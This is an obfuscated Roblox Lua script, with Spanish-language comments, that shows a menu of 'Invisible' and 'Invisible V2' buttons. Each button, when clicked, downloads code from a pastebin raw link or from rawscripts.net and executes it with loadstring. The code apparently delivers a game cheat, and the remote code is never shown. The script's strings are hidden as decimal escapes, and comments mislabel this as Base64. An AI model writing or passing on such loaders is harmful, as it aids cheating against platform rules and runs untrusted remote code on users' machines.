

local _A=game:GetService("Players")
local _B=game:GetService("TweenService")
local _C=_A.LocalPlayer
local _D=_C:WaitForChild("PlayerGui")
local _E=Instance.new("ScreenGui")
_E.Name="\66\111\116\111\110\101\115\65\110\105\109\97\99\105\111\110\71\117\115\97\110\111"
_E.ResetOnSpawn=false
_E.Parent=_D

local function _F(_G)
    task.spawn(function()
        local _H=0
        local _I=true
        while _G and _G.Parent do
            local _J=Color3.fromRGB(math.floor(_H*255),0,0)
            _G.TextColor3=_J
            if _G:IsA("TextButton") then _G.BorderColor3=_J end
            if _I then
                _H=_H+0.03+_H*0.02
                if _H>=1 then _H,_I=1,false end
            else
                _H=_H-0.03-(1-_H)*0.02
                if _H<=0 then _H,_I=0,true end
            end
            task.wait(0.05)
        end
    end)
end

local _K=Instance.new("TextLabel")
_K.Size=UDim2.new(1,0,0,40)
_K.Position=UDim2.new(0,0,0.1,0)
_K.BackgroundTransparency=1
_K.Text="\67\117\225\108\32\101\108\105\103\101\115"
_K.Font=Enum.Font.SourceSansBold
_K.TextSize=28
_K.TextColor3=Color3.fromRGB(255,0,0)
_K.Parent=_E
_F(_K)

local function _L(_M,_N,_O)
    local _P=Instance.new("TextButton")
    _P.Size=UDim2.new(0,140,0,60)
    _P.Position=_N
    _P.BackgroundTransparency=0.7
    _P.BackgroundColor3=Color3.fromRGB(80,80,80)
    _P.BorderSizePixel=3
    _P.BorderColor3=Color3.fromRGB(255,0,0)
    _P.Text=_M
    _P.Font=Enum.Font.SourceSansBold
    _P.TextSize=22
    _P.TextColor3=Color3.fromRGB(255,0,0)
    _P.Parent=_E

    _F(_P)

    _P.MouseButton1Click:Connect(function()
        local _Q=TweenInfo.new(0.5,Enum.EasingStyle.Quad,Enum.EasingDirection.InOut)
        _B:Create(_K,_Q,{TextTransparency=1}):Play()
        _B:Create(_K,_Q,{Size=UDim2.new(1,0,0,0)}):Play()

        for _, _R in pairs(_E:GetChildren()) do
            if _R:IsA("TextButton") then
                _B:Create(_R,_Q,{TextTransparency=1,BackgroundTransparency=1}):Play()
                _B:Create(_R,_Q,{Size=UDim2.new(0,0,0,0)}):Play()
                _B:Create(_R,_Q,{BorderColor3=Color3.new(1,1,1)}):Play()
            end
        end

        task.wait(0.5)
        _E:Destroy()

        if _O then
            local _S=loadstring(game:HttpGet(_O))
            _S()
        end
    end)
end

-- Invisible ofuscado en Base64
_L("\73\110\118\105\115\105\98\108\101",UDim2.new(0.2,0,0.4,0),"https://pastebin.com/raw/3Rnd9rHf")
-- Invisible V2 ofuscado en Base64
_L("\73\110\118\105\115\105\98\108\101\32\86\50",UDim2.new(0.6,0,0.4,0),"https://rawscripts.net/raw/Universal-Script-Fe-invisible-V2-51608")
